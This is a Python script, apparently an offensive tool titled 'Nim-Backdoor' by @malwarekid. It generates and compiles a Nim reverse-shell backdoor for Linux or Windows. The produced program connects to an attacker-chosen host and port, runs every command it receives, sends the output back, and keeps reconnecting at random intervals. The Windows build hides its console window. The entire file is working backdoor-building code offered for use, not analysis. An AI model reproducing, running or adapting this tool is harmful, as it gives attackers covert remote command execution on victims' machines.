import os
import subprocess
import ipaddress
import re

def validate_host(host):
    try:
        ipaddress.ip_address(host)
        return True
    except ValueError:
        hostname_regex = re.compile(
            r'^(([a-zA-Z0-9]|[a-zA-Z0-9][a-zA-Z0-9\-]*[a-zA-Z0-9])\.)*'
            r'([A-Za-z0-9]|[A-Za-z0-9][a-zA-Z0-9\-]*[a-zA-Z0-9])$'
        )
        return bool(hostname_regex.match(host))

def validate_port(port):
    return port.isdigit() and 1 <= int(port) <= 65535

def validate_os(os_type):
    return os_type.lower() in ['linux', 'windows']

def nim_compiler_exists():
    try:
        subprocess.run('nim --version', shell=True, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        return True
    except subprocess.CalledProcessError:
        return False

print("\033[38;2;255;69;172m" + r'''
    _   ___                 ____             __       __                
   / | / (_)___ ___        / __ \____ ______/ /______/ /___  ____  _____
  /  |/ / / __ `__ \______/ __  / __ `/ ___/ //_/ __  / __ \/ __ \/ ___/
 / /|  / / / / / / /_____/ /_/ / /_/ / /__/ ,< / /_/ / /_/ / /_/ / /    
/_/ |_/_/_/ /_/ /_/     /_____/\__,_/\___/_/|_|\__,_/\____/\____/_/     
                                                                        
                                                  By @malwarekid
''' + "\033[0m")

host = input("\033[32mEnter IP or Hostname:\033[0m ")
if not validate_host(host):
    print("\033[31mInvalid IP or Hostname.\033[0m")
    exit(1)

port = input("\033[32mEnter your Port number:\033[0m ")
if not validate_port(port):
    print("\033[31mInvalid port number.\033[0m")
    exit(1)

os_type = input("\033[36mChoose your OS\033[0m (\033[32mlinux\033[0m or \033[34mwindows\033[0m): ")
if not validate_os(os_type):
    print("\033[31mInvalid OS type.\033[0m")
    exit(1)

output_name = input("\033[36mEnter your output file name:\033[0m ")
if not re.match(r'^[\w\-. ]+$', output_name):
    print("\033[31mInvalid file name.\033[0m")
    exit(1)

if not nim_compiler_exists():
    print("\033[31mNim compiler not found.\033[0m")
    exit(1)

if os_type.lower() == 'linux':
    exec_command = 'result = execProcess(c)'
elif os_type.lower() == 'windows':
    exec_command = 'result = execProcess("cmd.exe /c " & c, options = {poUsePath, poDaemon, poStdErrToStdOut, poEvalCommand})'
else:
    print(f"\033[31mUnsupported OS:\033[0m {os_type}")
    exit(1)

nim_code = f'''
import net, os, osproc, strutils, random

proc exe(c: string): string =
  try:
    {exec_command}
  except:
    result = "Error executing command"

let address = "{host}"
let port = Port({port})

# Seed the random number generator for the retry delay
randomize()

while true:
  var sock = newSocket()
  try:
    sock.connect(address, port)
    
    # Connection successful loop
    while true:
      sock.send(os.getCurrentDir() & "> ")
      let cmd = sock.recvLine()
      
      # If recvLine is empty, the server closed the connection
      if cmd == "": 
        break
        
      let strippedCmd = cmd.strip()
      
      if strippedCmd == "exit":
        sock.send("Exiting session...\\n")
        break # Breaks inner loop to trigger a reconnect attempt later
      else:
        let result = exe(strippedCmd)
        sock.send(result & "\\n")
        
  except:
    # If connection fails or is lost, do nothing and proceed to sleep/retry
    discard
  finally:
    sock.close()

  # Wait before trying to reconnect to avoid spamming the network
  let delay = rand(5000..15000) # 5 to 15 seconds
  sleep(delay)
'''

try:
    with open('program.nim', 'w') as f:
        f.write(nim_code)
except Exception as e:
    print(f"\033[31mError writing to file: {e}\033[0m")
    exit(1)

if os_type.lower() == 'linux':
    compile_command = f'nim c -d=release --hints=off --verbosity=0 -o:{output_name} program.nim'
elif os_type.lower() == 'windows':
    compile_command = f'nim c -d=mingw -d=release --hints=off --verbosity=0 --app=gui -o:{output_name} program.nim'

try:
    subprocess.run(compile_command, shell=True, check=True)
    print(f"\n\033[36mOutput saved as\033[0m \033[31m{output_name}\033[0m")
    os.remove('program.nim')
except subprocess.CalledProcessError:
    print("\033[31mCompilation failed.\033[0m")
